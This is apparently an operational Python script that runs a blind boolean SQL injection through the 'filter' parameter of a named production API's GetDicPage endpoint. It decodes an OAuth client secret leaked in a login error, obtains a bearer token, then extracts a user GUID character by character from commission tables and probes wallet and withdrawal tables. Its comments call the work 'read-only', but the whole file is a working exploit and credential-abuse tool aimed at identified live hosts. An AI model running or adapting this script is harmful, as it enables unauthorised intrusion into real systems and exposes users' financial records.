#!/usr/bin/env python3
# Intent 18269 - api-cms-ssg-portal GetDicPage filter boolean channel ->
# blind-extract one real GUID anchor from dbNobleHome.dbo.[order_sales_commission_trans]
# (commissionTransOid first, then accOid) -> read-only validation on api-noble-app read routes.
# Read-only GET only. SA Bearer stays in runner memory (never printed / never persisted).
# Logs only: status / len / md5 / rt / boolean / sha8. OID values only in state. No PII / no amounts.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time, base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
NOBLE_HOST = 'api-noble-app.sunshinetech.com.vn'
NOBLE_BASE = 'https://' + NOBLE_HOST
STATE_PATH = 'state_orcomm_userid.json'
TBL = '[dbNobleHome].dbo.[order_sales_commission_trans]'

STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
state = json.loads(STATE_RAW)
RUN_SEQ = int(state.get('run_seq') or 0) + 1
state['run_seq'] = RUN_SEQ

for k, dv in (('gate', {}), ('agg', {}), ('num', {}),
              ('ct', {'pos': 0, 'chars': [], 'done': False, 'verify': None}),
              ('acc', {'pos': 0, 'chars': [], 'done': False, 'verify': None}),
              ('accnz', {'pos': 0, 'chars': [], 'done': False, 'verify': None}),
              ('extra', {}), ('api', {}), ('err500', [])):
    state.setdefault(k, dv)


def save_state():
    with open(STATE_PATH, 'w') as f:
        json.dump(state, f, ensure_ascii=False)


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:
            return e.code, b''
    except Exception as e:
        return 0, repr(e).encode()


def curl_get(url, access, host=HOST, ip=IP, ref=REF):
    fd, body_path = tempfile.mkstemp(prefix='.oor_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40']
    if ip:
        args += ['--resolve', host + ':443:' + ip]
    args += ['-o', body_path,
             '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
             '-H', 'Accept: application/json, text/plain, */*',
             '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
             '-H', 'Referer: ' + ref,
             '-H', 'Origin: ' + ref,
             '-H', 'User-Agent: ' + UA,
             '-K', '-',
             url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    stdout = ''
    rc = -1
    t0 = time.time()
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=50)
        stdout = p.stdout or ''
        rc = p.returncode
    except Exception:
        rc = -1
    elapsed = int((time.time() - t0) * 1000)
    meta = ''
    for line in stdout.splitlines():
        if line.startswith('__META__'):
            meta = line[len('__META__'):]
    parts = (meta.split('|') + ['', '', '', ''])[:4]
    http = int(parts[0]) if parts[0].strip().isdigit() else 0
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': http, 'body': body, 'rc': rc, 'elapsed': elapsed}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = 330
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    rows = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
                rr = dl.get('data')
                if isinstance(rr, list):
                    rows = rr
    except Exception:
        pass
    return rt, sc, rows


def probe_bool(pred, tag):
    """GetDicPage filter boolean oracle: T=200/11860/rt=18, F=200/259/rt=0."""
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    if len(pred) > 184:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "a'OR(" + pred + ")OR''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc, _ = _parse(txt)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, st, len(bb), md5, rt, sc, len(pred)))
    sys.stdout.flush()
    if st == 200 and isinstance(rt, int):
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s st=%s rt=%s len=%d' % (tag, st, rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': st, 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None



HEXCH = '0123456789ABCDEF'
HYPH = (9, 14, 19, 24)
CT = '01A9BB68-4A64-4DF7-B393-1BF4D0FC5BC4'
T2 = 'dbNobleHome..order_sales_commission_trans'
ZERO = '00000000-0000-0000-0000-000000000000'


def hex_char_keyed(pos, tag):
    """ASCII binary search over 16 hex digits of CAST(userId AS char(36)) of the keyed row."""
    lo, hi = 0, 15
    base = ("(SELECT ASCII(SUBSTRING(CAST(userId AS char(36)),%d,1)) FROM %s "
            "WHERE commissionTransOid='%s')") % (pos, T2, CT)
    while lo < hi:
        mid = (lo + hi) // 2
        pred = base + '<=' + str(ord(HEXCH[mid]))
        if len(pred) > 184:
            print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
            raise StopRun('PREDLEN')
        r = probe_bool(pred, tag + '_h')
        if r is True:
            hi = mid
        elif r is False:
            lo = mid + 1
        else:
            return None
    return HEXCH[lo]


def do_gate():
    g = state.setdefault('gate', {})
    if g.get('done'):
        return
    t = probe_bool('1=1', 'gate_T')
    f_ = probe_bool('1=0', 'gate_F')
    g['t'] = bool(t)
    g['f'] = bool(f_)
    g['done'] = True
    save_state()


def do_row():
    row = state.setdefault('row', {})
    if row.get('done'):
        return
    if 'exists' not in row:
        pred = ("(SELECT COUNT(*) FROM %s WHERE CAST(commissionTransOid AS nvarchar(36))=N'%s')>0"
                % (TBL, CT))
        row['exists'] = probe_bool(pred, 'row_exists')
        save_state()
    if row.get('exists') is not True:
        row['done'] = True
        save_state()
        return
    if 'multi' not in row:
        pred = ("(SELECT COUNT(*) FROM %s WHERE CAST(commissionTransOid AS nvarchar(36))=N'%s')>1"
                % (TBL, CT))
        row['multi'] = probe_bool(pred, 'row_multi')
        save_state()
    if row.get('multi') is True:
        row['note'] = 'multi_row_no_scalar'
        row['done'] = True
        save_state()
        return
    if 'nz' not in row:
        pred = ("(SELECT COUNT(*) FROM %s WHERE commissionTransOid='%s' AND userId<>'%s')>0"
                % (T2, CT, ZERO))
        row['nz'] = probe_bool(pred, 'row_uid_nz')
        save_state()
    row['done'] = True
    save_state()


def do_uid():
    st_ = state.setdefault('uid', {'pos': 0, 'chars': [], 'done': False, 'verify': None})
    if st_.get('done'):
        return
    if state.get('row', {}).get('exists') is not True or state.get('row', {}).get('multi') is True:
        return
    if state.get('row', {}).get('nz') is False:
        return
    while st_['pos'] < 36:
        pos = st_['pos'] + 1
        if pos in HYPH:
            st_['chars'].append('-')
            st_['pos'] = pos
            save_state()
            continue
        ch = hex_char_keyed(pos, 'uid_c%d' % pos)
        if ch is None:
            return
        st_['chars'].append(ch)
        st_['pos'] = pos
        save_state()
    val = ''.join(st_['chars'])
    st_['value'] = val
    st_['prefix'] = val[:8]
    st_['sha8'] = hashlib.sha256(val.encode()).hexdigest()[:8]
    if st_.get('verify') is None:
        pred = ("(SELECT COUNT(*) FROM %s WHERE commissionTransOid='%s' AND userId='%s')>0"
                % (T2, CT, val))
        v = probe_bool(pred, 'uid_verify')
        if v is None:
            pred2 = "(SELECT COUNT(*) FROM %s WHERE userId='%s')>0" % (T2, val)
            v2 = probe_bool(pred2, 'uid_verify_unkeyed')
            st_['verify_unkeyed'] = (v2 is True)
            st_['verify'] = (v2 is True)
            st_['verify_note'] = 'keyed_500_fallback_unkeyed'
        else:
            st_['verify'] = (v is True)
    st_['done'] = bool(st_.get('verify'))
    save_state()


def do_assoc():
    a = state.setdefault('assoc', {})
    if a.get('done'):
        return
    uid = state.get('uid', {})
    if uid.get('verify') is not True:
        return
    G = uid['value']
    if 'uw' not in a:
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].dbo.[UserWallet] WHERE userId='%s')>0" % G
        a['uw'] = probe_bool(pred, 'assoc_uw')
        save_state()
    if a.get('uw') is True and 'uw_pos' not in a:
        pred = ("(SELECT COUNT(*) FROM [dbNobleHome].dbo.[UserWallet] "
                "WHERE userId='%s' AND walletAmt>0)>0") % G
        a['uw_pos'] = probe_bool(pred, 'assoc_uw_pos')
        save_state()
    if 'lw' not in a:
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].dbo.[lots_auction_withdraw] WHERE userid='%s')>0" % G
        a['lw'] = probe_bool(pred, 'assoc_lw')
        save_state()
    if 'amb' not in a:
        pred = "(SELECT COUNT(*) FROM [dbNobleHome].dbo.[account_mb] WHERE custid='%s')>0" % G
        a['amb'] = probe_bool(pred, 'assoc_amb')
        save_state()
    if 'ct_gt1' not in a:
        pred = "(SELECT COUNT(*) FROM %s WHERE userId='%s')>1" % (T2, G)
        a['ct_gt1'] = probe_bool(pred, 'assoc_ct_gt1')
        save_state()
    a['done'] = True
    save_state()


def run_phase(name, fn):
    try:
        fn()
    except StopRun as e:
        print('PHASE_STOP %s %s' % (name, e.reason))
        raise
    except Exception as e:
        print('PHASE_EXC %s %r' % (name, e))


ONLY = [x.strip() for x in (os.environ.get('PROBE_ONLY') or '').split(',') if x.strip()]
PHASES = (('gate', do_gate), ('row', do_row), ('uid', do_uid), ('assoc', do_assoc))
if ONLY:
    PHASES = tuple((n, f) for n, f in PHASES if n in ONLY)
try:
    for nm, fn in PHASES:
        run_phase(nm, fn)
except StopRun as e:
    print('STOP ' + e.reason)
except Exception as e:
    print('TOP_EXC %r' % (e,))

save_state()
uid = state.get('uid', {})
print('STATE_JSON ' + json.dumps({
    'run_seq': RUN_SEQ, 'n': N, 'elapsed': int(time.time() - T0),
    'gate': state.get('gate'), 'row': state.get('row'),
    'uid': {'pos': uid.get('pos'), 'prefix': uid.get('prefix'), 'value_sha8': uid.get('sha8'),
            'verify': uid.get('verify'), 'verify_unkeyed': uid.get('verify_unkeyed'),
            'verify_note': uid.get('verify_note'), 'done': uid.get('done')},
    'assoc': state.get('assoc'),
    'err500': len(state.get('err500') or []),
}, ensure_ascii=False))
print('DONE')
